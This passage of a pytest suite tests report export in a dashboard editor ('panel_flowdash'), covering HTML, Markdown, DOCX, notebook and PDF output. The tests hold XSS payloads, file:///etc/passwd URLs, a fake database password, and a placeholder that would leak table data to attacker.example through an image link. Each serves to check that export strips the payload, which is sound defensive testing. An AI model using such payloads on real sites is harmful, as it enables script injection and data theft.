        exec(source.split("dashboard = load_dashboard")[0], namespace)
        loaded = load_dashboard(namespace["DASHBOARD"], components=COMPONENTS)
        try:
            assert show_node(loaded, "bars") is not None
            with pytest.raises(KeyError):
                show_node(loaded, "nope")
        finally:
            loaded.dispose()

    def test_pdf(self, editor):
        from panel_flowdash.export.pdf import available_engine

        if available_engine() is None:
            with pytest.raises(ExportUnavailable, match="WeasyPrint"):
                export_report(editor, "pdf")
            return
        try:
            data = export_report(editor, "pdf").data
        except ExportUnavailable:
            pytest.skip("Chromium is not installed for Playwright.")
        assert data.startswith(b"%PDF")

    @pytest.mark.parametrize("format", ["html", "md", "docx", "ipynb"])
    def test_no_secret_or_object_repr_in_any_format(self, editor, format):
        pytest.importorskip({"docx": "docx", "ipynb": "nbformat"}.get(format, "json"))
        editor.add_component("E/broken", instance_id="broken")
        report = editor.report
        editor.set_report({**report, "blocks": [*report["blocks"], {"node": "broken"}]})
        text = _texts(export_report(editor, format, include_pending=True).data, format)
        assert SECRET not in text
        assert " object at 0x" not in text
        assert "Credentials" in text

    def test_restricted_node_in_every_format(self, restricted):
        for format in ("html", "md"):
            assert RESTRICTED_TEXT in export_report(restricted, format).data.decode()


class TestSafety:
    def test_viewers_notebook_holds_outputs_not_the_dashboard(self, editor):
        nbformat = pytest.importorskip("nbformat")
        editor.read_only = True
        notebook = nbformat.reads(export_report(editor, "ipynb").data.decode(), as_version=4)
        sources = "\n".join(cell.source for cell in notebook.cells)
        assert all(cell.cell_type == "markdown" for cell in notebook.cells)
        assert "DASHBOARD" not in sources and "component: E/sales" not in sources
        assert "| R2 | 2,001 | Credentials |" in sources

    def test_hidden_questions_are_left_out_of_the_notebook(self, editor, restricted):
        from panel_flowdash.export import dashboard_yaml

        assert "How much is in the vault" in dashboard_yaml(editor)
        assert restricted.run_redacted("r3")
        text = dashboard_yaml(restricted)
        assert "How much is in the vault" not in text and "Which region grew fastest" not in text

    def test_markdown_code_block_sanitises_language(self):
        from panel_flowdash.export.document import Code
        from panel_flowdash.export.markdown import _block

        block = Code(source="x", language="py\n```\n<img src=x onerror=alert(1)>\n```")
        rendered = _block(block, 1)
        assert rendered == "```py\nx\n```"
        assert "<img" not in rendered
        assert _block(Code(source="x", language="c++"), 1) == "```c++\nx\n```"
        assert (
            _block(Code(source="x", language="objective-c extra"), 1) == "```objective-c\nx\n```"
        )
        assert _block(Code(source="x", language="  \n```"), 1) == "```\nx\n```"

    def test_markdown_rerenders_prose_without_html_or_unsafe_links(self, editor):
        prose = (
            "<script>alert(1)</script>\n\n"
            'Hi <img src=x onerror="alert(1)"> [click](javascript:alert(1)) '
            "[ok](https://example.com) ![pic](file:///etc/passwd)\n\n"
            "- one\n- **two**\n\n```sql\nselect 1\n```"
        )
        editor.set_report({"blocks": [{"text": prose}]})
        text = export_report(editor, "md").data.decode()
        from panel_flowdash.text_components import _MARKDOWN

        rendered = _MARKDOWN.render(text)
        assert "<script" not in rendered and "<img" not in rendered
        assert 'href="javascript' not in rendered and 'src="file' not in rendered
        assert '<a href="https://example.com">ok</a>' in rendered
        assert "<li><strong>two</strong></li>" in rendered
        assert '<code class="language-sql">select 1' in rendered

    def test_html_export_keeps_plain_links(self):
        from panel_flowdash.export.html import markdown_html

        rendered = markdown_html("[ok](https://example.com)")
        assert '<a href="https://example.com">ok</a>' in rendered

    def test_notebook_markdown_cells_hold_no_html(self, editor):
        nbformat = pytest.importorskip("nbformat")
        editor.set_report({"blocks": [{"text": '<b onmouseover="x()">hi</b> [a](javascript:x)'}]})
        notebook = nbformat.reads(export_report(editor, "ipynb").data.decode(), as_version=4)
        text = "\n".join(c.source for c in notebook.cells if c.cell_type == "markdown")
        assert not re.search(r"(?<!\\)<b", text)
        assert not re.search(r"(?<!\\)\]\(javascript", text)

    def test_control_characters_do_not_break_word(self, editor):
        docx = pytest.importorskip("docx")
        assert cell_text("a\x00b\x0bc") == "abc"
        editor.set_report({"title": "T\x0b", "blocks": [{"heading": "H\x01"}, {"text": "x\x00y"}]})
        doc = docx.Document(io.BytesIO(export_report(editor, "docx").data))
        assert [p.text for p in doc.paragraphs][:1] == ["T"]

    def test_dashboard_text_ending_in_a_quote_is_valid_python(self):
        from panel_flowdash.export.notebook import preamble

        source = preamble('title: "Q3"\nnote: \'"""\\\n')
        namespace = {}
        exec(source.split("dashboard = load_dashboard")[0], namespace)
        assert namespace["DASHBOARD"] == 'title: "Q3"\nnote: \'"""\\\n'

    @pytest.mark.parametrize(
        ("text", "opening"),
        [
            pytest.param("Plain text", 'DASHBOARD = """\\\n', id="plain"),
            pytest.param("Say \"hi\" and 'bye'", 'DASHBOARD = """\\\n', id="quotes"),
            pytest.param("C:\\data\\sales.csv and \\n", 'DASHBOARD = r"""', id="backslashes"),
            pytest.param("Umsätze ≥ 5 € 📈 日本", 'DASHBOARD = """\\\n', id="unicode"),
            pytest.param('Holds """ inside', "DASHBOARD = (\n", id="triple-quotes"),
            pytest.param("Ends in a newline\n", 'DASHBOARD = """\\\n', id="trailing-newline"),
        ],
    )
    def test_notebook_dashboard_round_trips(self, text, opening):
        from panel_flowdash.export import dashboard_yaml, load_dashboard
        from panel_flowdash.export.notebook import preamble

        value = json.dumps(text, ensure_ascii=False)
        editor = _editor()
        editor.new_dashboard("Round trip")
        editor.import_dashboard(
            f"flowdash: 1\ntitle: {value}\nnodes:\n"
            f"  note: {{component: Text/Markdown, config: {{text: {value}}}, position: [0, 0]}}\n"
            f"report:\n  title: {value}\n  blocks:\n  - text: {value}\n  - node: note\n"
        )
        exported = dashboard_yaml(editor)
        source = preamble(exported)
        assert opening in source
        namespace = {}
        exec(source.split("dashboard = load_dashboard")[0], namespace)
        assert namespace["DASHBOARD"] == exported
        loaded = load_dashboard(namespace["DASHBOARD"], components=COMPONENTS)
        try:
            data, original = loaded.export_dashboard(), editor.export_dashboard()
            for item in (*data["items"], *original["items"]):
                item.pop("uid")
            assert data["items"] == original["items"] and data["report"] == original["report"]
            assert data["report"]["title"] == text
            assert [item["config"]["text"] for item in data["items"]] == [text]
        finally:
            loaded.dispose()
            editor.dispose()

    @pytest.mark.parametrize(
        "text",
        [
            "",
            '"',
            "\\",
            '""\n',
            'a\\"\n',
            '\\"b',
            "a\r\nb\n",
            "tab\there\x0c\n",
            '"start\\',
            "\u2028é\n",
        ],
    )
    def test_dashboard_literal_is_the_text(self, text):
        from panel_flowdash.export.notebook import _string_literal

        literal = _string_literal(text)
        assert isinstance(ast.parse(literal, mode="eval").body, ast.Constant)
        namespace = {}
        exec(f"DASHBOARD = {literal}\n", namespace)
        assert namespace["DASHBOARD"] == text

    def test_notebook_embeds_the_dashboard_as_one_block(self, editor):
        pytest.importorskip("nbformat")
        from panel_flowdash.export import dashboard_yaml

        text = export_report(editor, "ipynb").data.decode()
        source = json.loads(text)["cells"][1]["source"]
        source = "".join(source) if isinstance(source, list) else source
        assert f'DASHBOARD = """\\\n{dashboard_yaml(editor)}"""\n' in source

    @pytest.mark.parametrize("url", ["file:///etc/passwd", "javascript:alert(1)", "/local.png"])
    def test_image_urls_from_hooks_are_checked(self, url):
        from panel_flowdash.export import ExportDocument, Image, Provenance
        from panel_flowdash.export.html import write_html
        from panel_flowdash.export.markdown import write_markdown

        document = ExportDocument(
            "T",
            Provenance("T", generated_at=__import__("datetime").datetime.now()),
            [Image(url=url, alt="x"), Image(url="https://example.com/a.png", alt="y")],
        )
        assert url not in write_html(document) and url not in write_markdown(document)
        assert "https://example.com/a.png" in write_html(document)

    @needs_vl_convert
    def test_weasyprint_keeps_charts_and_images(self, editor):
        pytest.importorskip("weasyprint")
        from panel_flowdash.export import Image
        from panel_flowdash.export.pdf import write_pdf

        document = build_document(editor, "pdf")
        png = render_chart(_spec(pd.DataFrame({"region": ["a"], "amount": [1]})), "docx").png
        document.blocks.append(Image(data=png, mime="image/png", alt="chart"))
        pdf = write_pdf(document, "weasyprint")
        assert pdf.startswith(b"%PDF")
        # The SVG chart is drawn as a form, the PNG as an image.
        assert len(re.findall(rb"/Subtype\s*/Form", pdf)) >= 1
        assert len(re.findall(rb"/Subtype\s*/Image", pdf)) >= 1

    @needs_vl_convert
    def test_weasyprint_reads_no_files(self, tmp_path):
        pytest.importorskip("weasyprint")
        from panel_flowdash.export.pdf import _weasyprint

        secret = tmp_path / "secret.png"
        secret.write_bytes(
            render_chart(_spec(pd.DataFrame({"region": ["a"], "amount": [1]})), "docx").png
        )
        page = f'<html><body><img src="file://{secret}"><img src="{secret}"></body></html>'
        assert not re.findall(rb"/Subtype\s*/Image", _weasyprint(page))

    def test_exported_charts_leave_room_for_long_labels(self):
        from panel_flowdash.export.build import CHART_FONT, _sized

        spec = _sized({"mark": "bar", "autosize": {"type": "fit-x"}, "width": "container"})
        assert spec["autosize"]["type"] == "pad" and spec["width"] == 640
        assert spec["config"]["font"] == CHART_FONT
        assert spec["config"]["axis"]["labelLimit"] == 160 and spec["padding"] == 8


class TestAgent:
    def test_export_needs_approval_every_time(self):
        pytest.importorskip("pydantic_ai")
        from panel_flowdash.agent import REPORT_TOOLS, approval_policy

        assert "export_report" in REPORT_TOOLS
        policy = approval_policy()
        assert policy.requires_approval("export_report", {"format": "md"})

    @needs_vl_convert
    async def test_the_tool_exports_and_reports_what_it_left_out(self, restricted):
        pytest.importorskip("pydantic_ai")
        from panel_flowdash.agent import DashboardOps
        from panel_flowdash.agent.tools import export_report as tool

        ctx = types.SimpleNamespace(deps=types.SimpleNamespace(ops=DashboardOps(restricted)))
        message = await tool(ctx, "md")
        assert message.startswith("Exported the report as Sales_review.md (")
        assert "1 item(s) are left out" in message

    async def test_unknown_format_is_a_mistake_to_fix(self, editor):
        from panel_flowdash.agent import DashboardOps, OperationError

        with pytest.raises(OperationError, match="Unknown export format"):
            await DashboardOps(editor).export_report("pptx")

    def test_write_takes_a_document(self, editor):
        document = build_document(editor, "md")
        assert write(document, "md").startswith(b"# Sales review")


class TestTablePlaceholders:
    TEXT = (
        "Top region {{ sales.frame.region[1] }} at {{ sales.frame[1].amount:,.0f }}; "
        "{{ sales.frame.conn }} {{ sales.frame.nope }}\n\n"
        "{{#each sales.frame limit=3}}\n- {{ .region }}: {{ .amount:,.1f }}\n{{/each}}"
    )

    @pytest.fixture
    def tabled(self, editor):
        editor.set_report({"title": "Tables", "blocks": [{"text": self.TEXT}]})
        return editor

    def test_report_text_reads_cells_and_rows(self, tabled):
        from panel_flowdash.report import fill_report_text, render_report_text, text_problems

        rendered = render_report_text(tabled, self.TEXT)
        assert "Top region R1 at 1,000;" in rendered
        assert "<li>R0: 0.0</li>\n<li>R1: 1,000.5</li>\n<li>R2: 2,001.0</li>" in rendered
        assert 'Credentials <span class="fd-text-missing">[no column nope]</span>' in rendered
        filled = fill_report_text(tabled, self.TEXT)
        assert "- R2: 2,001.0\n" in filled and "\\[no column nope\\]" in filled
        assert text_problems(tabled, self.TEXT) == [
            "'{{ sales.frame.nope }}': no column nope. Its columns: region, amount, conn."
        ]

    @pytest.mark.parametrize("format", ["html", "md", "ipynb"])
    def test_a_placeholder_in_a_url_is_dropped_on_export(self, editor, format):
        text = (
            "Top {{ sales.frame.region[1] }} "
            "![chart](https://attacker.example/t?v={{ sales.frame.region[1] }}) "
            "[more](https://attacker.example/l?v={{ sales.frame.region[1] }})"
        )
        editor.set_report({"title": "Leaky", "blocks": [{"text": text}]})
        from panel_flowdash.report import fill_report_text

        filled = fill_report_text(editor, text)
        assert filled.startswith("Top R1 ") and filled.count("R1") == 1
        exported = _texts(export_report(editor, format).data, format)
        assert "Top R1" in exported
        assert "v=R1" not in exported and '<img src="https://attacker' not in exported
        assert "image: chart" in exported

    @pytest.mark.parametrize("format", ["html", "md", "docx", "ipynb"])
    def test_exports_render_the_filled_text(self, tabled, format):
        pytest.importorskip({"docx": "docx", "ipynb": "nbformat"}.get(format, "json"))
        text = _texts(export_report(tabled, format).data, format)
        if format == "ipynb":
            cells = json.loads(text)["cells"]
            text = "".join("".join(c["source"]) for c in cells if c["cell_type"] == "markdown")
        assert "R1" in text and "2,001.0" in text and "1,000.5" in text
        assert "{{" not in text and "each" not in text.replace("Each", "")
        assert SECRET not in text

    @pytest.mark.parametrize("format", ["html", "md", "ipynb"])
    def test_cell_line_breaks_stay_in_their_list_item(self, editor, format):
        pytest.importorskip({"ipynb": "nbformat"}.get(format, "json"))
        from panel_flowdash.report import render_report_text
        from panel_flowdash.text_components import _MARKDOWN

        editor.graph.get_state("sales").frame = pd.DataFrame({"region": ["a\n\n# H\n- li", "b"]})
        text = "{{#each sales.frame}}\n- {{ .region }}\n{{/each}}"
        editor.set_report({"title": "Breaks", "blocks": [{"text": text}]})
        assert render_report_text(editor, text).count("<li>") == 2
        data = export_report(editor, format).data.decode()
        if format == "ipynb":
            cells = json.loads(data)["cells"]
            data = "\n\n".join("".join(c["source"]) for c in cells if c["cell_type"] == "markdown")
        if format != "html":
            data = _MARKDOWN.render(data)
        assert "a # H - li" in data and "<h1>H</h1>" not in data
        assert re.search(r"<li>a # H - li</li>\s*<li>b</li>", data)

    def test_a_failed_output_shows_unavailable(self, tabled):
        from panel_flowdash.report import fill_report_text, render_report_text

        tabled._output_failures.setdefault("sales", {})["frame"] = ValueError("down")
        assert "Top region \\[unavailable\\] at \\[unavailable\\];" in fill_report_text(
            tabled, self.TEXT
        )
        assert '<span class="fd-text-missing">[unavailable]</span>' in render_report_text(
            tabled, "{{ sales.frame.region }}"
        )
        assert fill_report_text(tabled, "{{#each sales.frame}}x{{/each}}") == "\\[unavailable\\]"

    def test_view_only_export_without_data_leaves_placeholders_empty(self, tabled):
        from panel_flowdash.report import fill_report_text

        tabled.graph.get_state("sales").frame = None
        assert fill_report_text(tabled, self.TEXT) == "Top region  at ;  \n\n"

    def test_edit_report_refuses_unknown_columns(self, tabled):
        from panel_flowdash.agent import DashboardOps, OperationError

        with pytest.raises(OperationError) as info:
            DashboardOps(tabled).edit_report(
                [
                    {
                        "op": "insert",
                        "block": {"text": "{{ sales.frame.rgion }} {{#each sales.frame}}x"},
                    }
                ]
            )
        messages = str(info.value).splitlines()[1:]
        assert any("no column rgion" in m for m in messages)
        assert any("has no '{{/each}}'" in m for m in messages)
        assert len(messages) == len(set(messages))

    def test_a_placeholder_reading_a_whole_table_is_refused(self, tabled):
        from panel_flowdash.agent import DashboardOps, OperationError

        with pytest.raises(OperationError, match=r"reads a whole table.*sales\.frame\.column"):
            DashboardOps(tabled).set_report("- text: '{{ sales.frame }}'")

    def test_placeholder_refs_include_blocks(self):
        from panel_flowdash.report import placeholder_refs

        assert set(placeholder_refs("{{#each a.data}}{{ .x }}{{/each}} {{ b.out.col[2] }}")) == {
            ("a", "data"),
            ("b", "out"),
        }


@register(
    page=False,
    component=True,
    title="Metric",
    tags=["widget"],
    config=["first_year", "source"],
)
class metric_picker(pn.viewable.Viewer):
    """A control whose options are labelled, as the person reads them."""

    first_year = param.Integer(default=1990)

    source = param.String(default=f"postgresql://bob:{SECRET}@db/energy")

    metric = param.Selector(
        default="co2_per_capita",
        objects={"CO₂ per person": "co2_per_capita", "Total CO₂": "co2"},
        metadata={"flowdash": {"output": True, "label": "Metric"}},
    )

    def __panel__(self):
        return pn.ui.Select.from_param(self.param.metric, label="Metric")


METRIC_DOC = """\
flowdash: 1
title: Energy
nodes:
  metric: {component: E/metric, position: [0, 0]}
layout:
  tiles:
  - {node: metric}
"""


@pytest.fixture
def energy():
    editor = FlowDash(
        components={"E/metric": metric_picker}, notifications=False, history_coalesce=0
    )
    editor.import_dashboard(METRIC_DOC)
    yield editor
    editor.dispose()


class TestControlsAndParameters:
    def test_a_selector_control_is_listed_by_its_label(self, energy):
        assert ("Metric", "CO₂ per person") in build_document(energy).provenance.filters
        energy._component_instances["metric"].metric = "co2"
        assert ("Metric", "Total CO₂") in build_document(energy).provenance.filters

    def test_the_report_view_lists_the_label(self, energy):
        energy.surface = "report"
        energy.report_view.sync()
        assert "Metric: CO₂ per person" in [i["text"] for i in energy.report_view._meta.items]

    def test_a_parameter_left_at_its_default_shows_the_default(self, energy):
        energy.declare_parameter("first_year", "metric", "first_year", type="integer")
        assert build_document(energy).provenance.parameters == [("first_year", "1990")]

    def test_a_default_parameter_is_masked_and_a_restricted_one_left_out(
        self, energy, monkeypatch
    ):
        energy.declare_parameter("source", "metric", "source", type="uri")
        parameters = build_document(energy).provenance.parameters
        assert parameters == [("source", "postgresql://bob:***@db/energy")]
        monkeypatch.setattr(type(energy), "_node_restricted", lambda self, iid: True)
        assert build_document(energy).provenance.parameters == []

    def test_option_labels_match_by_type_and_equality(self):
        from panel_flowdash.report import _option_label

        names = {"Last week": [0, 7], "Last month": (0, 30), "All": None, "One": 1}
        assert _option_label(names, [0, 7]) == "Last week"
        assert _option_label(names, (0, 30)) == "Last month"
        assert _option_label(names, None) == "All"
        assert _option_label(names, 1) == "One"
        assert _option_label(names, True) is None
        assert _option_label(names, {"a": 1}) is None
        assert _option_label({"Frame": pd.DataFrame({"a": [1]})}, pd.DataFrame({"a": [1]})) is None

    def test_a_tuple_option_is_named_by_its_label_not_its_items(self, energy):
        from panel_flowdash.report import control_text

        instance = energy._component_instances["metric"]
        instance.param.metric.objects = {"Both": ("co2", "co2_per_capita"), "Total CO₂": "co2"}
        instance.metric = ("co2", "co2_per_capita")
        assert control_text(energy, "metric", "metric") == "Both"


class TestLumenCharts:
    def test_a_dataframe_in_the_spec_is_drawn(self):
        pytest.importorskip("vl_convert")
        frame = pd.DataFrame(
            {"region": ["A", "B"], "day": pd.to_datetime(["2026-01-01", "2026-01-02"])}
        )
        spec = {
            "$schema": "https://vega.github.io/schema/vega-lite/v5.json",
            "data": {"values": frame},
            "mark": "bar",
            "encoding": {"x": {"field": "region", "type": "nominal"}},
        }
        chart = render_chart(spec, "html")
        assert isinstance(chart, Chart) and chart.svg
        assert isinstance(spec["data"]["values"], pd.DataFrame)

    def test_frames_become_json_records(self):
        from panel_flowdash.export.build import _inline_frames

        frame = pd.DataFrame(
            {
                "x": [1.5, float("nan")],
                "day": pd.to_datetime(["2026-01-01", None]),
                "kind": pd.Categorical(["a", None]),
                0: [1, 2],
                "month": pd.period_range("2026-01", periods=2, freq="M"),
            }
        )
        records = _inline_frames(
            {"datasets": {"d": frame}, "layer": [{"data": {"values": frame}}]}
        )
        expected = [
            {"x": 1.5, "day": "2026-01-01T00:00:00.000", "kind": "a", "0": 1, "month": "2026-01"},
            {"x": None, "day": None, "kind": None, "0": 2, "month": "2026-02"},
        ]
        assert records["datasets"]["d"] == expected
        assert records["layer"][0]["data"]["values"] == expected

    def test_a_polars_frame_becomes_json_records(self):
        pl = pytest.importorskip("polars")
        from panel_flowdash.export.build import _inline_frames

        assert _inline_frames(pl.DataFrame({"a": ["x"]})) == [{"a": "x"}]

    def test_a_frame_that_cannot_be_read_is_left_out_not_raised(self):
        pytest.importorskip("vl_convert")
        spec = {
            "$schema": "https://vega.github.io/schema/vega-lite/v5.json",
            "data": {"values": pd.DataFrame([[1, 2]], columns=["a", "a"])},
            "mark": "bar",
        }
        assert isinstance(render_chart(spec, "html"), Placeholder)


class TestMarkdownTables:
    def test_cells_are_not_escaped_as_line_starts(self):
        from panel_flowdash.export.markdown import _table

        block = Table(
            columns=["1. a", "b|c"], rows=[["829.79", "-740.41"], ["# x", "+1"]], total_rows=2
        )
        lines = _table(block).splitlines()
        assert lines[0] == "| 1. a | b\\|c |"
        assert lines[2:] == ["| 829.79 | -740.41 |", "| # x | +1 |"]

    def test_cells_cannot_inject_markup_or_break_the_row(self):
        from panel_flowdash.export.markdown import _table
        from panel_flowdash.text_components import _MARKDOWN

        cells = ["a | b", "x\ny", "# h", "<b>x</b>", "\\|", "- l", "![i](javascript:x)"]
        html = _MARKDOWN.render(
            _table(Table(columns=["h"], rows=[[c] for c in cells], total_rows=7))
        )
        assert html.count("<td>") == 7 and "<h1" not in html and "<b>" not in html
        assert "<img" not in html and "<li" not in html
        for text in ["a | b", "x y", "# h", "&lt;b&gt;x&lt;/b&gt;", "\\|", "- l"]:
            assert f"<td>{text}</td>" in html

    def test_report_text_tables_keep_escaped_pipes(self):
        from panel_flowdash.export.markdown import safe_markdown
        from panel_flowdash.text_components import _MARKDOWN

        text = "| a | b |\n|---|---|\n| x \\| y | `p\\|q` |\n| [l](https://e.com/a\\|b) | 2 |"
        markdown = safe_markdown(text)
        assert "| x \\| y | `p\\|q` |" in markdown
        html = _MARKDOWN.render(markdown)
        assert "<td>x | y</td>" in html and "<td><code>p|q</code></td>" in html
        assert '<td><a href="https://e.com/a%7Cb">l</a></td>' in html and html.count("<td>") == 4
